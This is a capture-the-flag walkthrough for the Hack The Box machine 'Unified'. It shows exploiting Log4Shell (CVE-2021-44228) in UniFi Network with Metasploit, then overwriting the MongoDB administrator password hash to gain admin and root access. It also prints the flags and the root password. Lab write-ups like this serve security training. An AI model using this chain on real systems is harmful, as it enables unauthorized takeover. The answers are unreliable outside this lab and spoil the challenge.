# Hack The Box - Starting Point - Unified


## Which are the first four open ports?

- Answer: 22, 6789, 8080, 8443

## What is the title of the software that is running running on port 8443?

- Answer: Unifi Network

## What is the version of the software that is running?

- Answer: 6.4.54

## What is the CVE for the identified vulnerability?

- Answer: CVE-2021-44228

## What protocol does JNDI leverage in the injection?

- Answer: LDAP

## What tool do we use to intercept the traffic, indicating the attack was successful?

- Answer: tcpdump

## What port do we need to inspect intercepted traffic for?

- Answer: 389

## User Flag

- Command: msfconsole

- Command: search CVE-2021-44228

- Command: use 12

Set all parameters

- Command: exploit

- Answer: 6ced1a6a89e666c0620cdb10262ba127

CTRL + Z ( background it )

- Command: sessions

- Command: sessions -u 1

- Command: sessions 2 ( Upgraded shell ) 

## What port is the MongoDB service running on?

- Answer: 27117

## What is the default database name for UniFi applications?

- Command: mongo --port 27117

- Answer: ace

## What is the function we use to enumerate users within the database in MongoDB?

- Answer: db.admin.find()

## What is the function we use to update users within the database in MongoDB?

- Answer: db.admin.update()

- Command: use ace

Generate a sha 512 password

- Command: mkpasswd -m sha-512 "Password"

$6$tG4QMBHymGqVXZOI$q986wHw0dZbyyPbJk/9Xujs7mdfHDSi4YeBTe0L4FowYx/s.zecMqc34rgct4.gc9dhPZmVDK47Ab4iEw25pb.

- Command: 

db.admin.updateOne({ name: "administrator" }, { $set: { x_shadow: "$6$tG4QMBHymGqVXZOI$q986wHw0dZbyyPbJk/9Xujs7mdfHDSi4YeBTe0L4FowYx/s.zecMqc34rgct4.gc9dhPZmVDK47Ab4iEw25pb." } }) 

Visit website on por 8443

## What is the password for the root user?

Login to the website https://MACHIENE-IP:8443 -> settings -> Site -> scroll all the way down

- Answer: NotACrackablePassword4U2022

## Root Flag

SSH into the machiene as root

Answer: e50bc93c75b634e4b272d2f771c33681
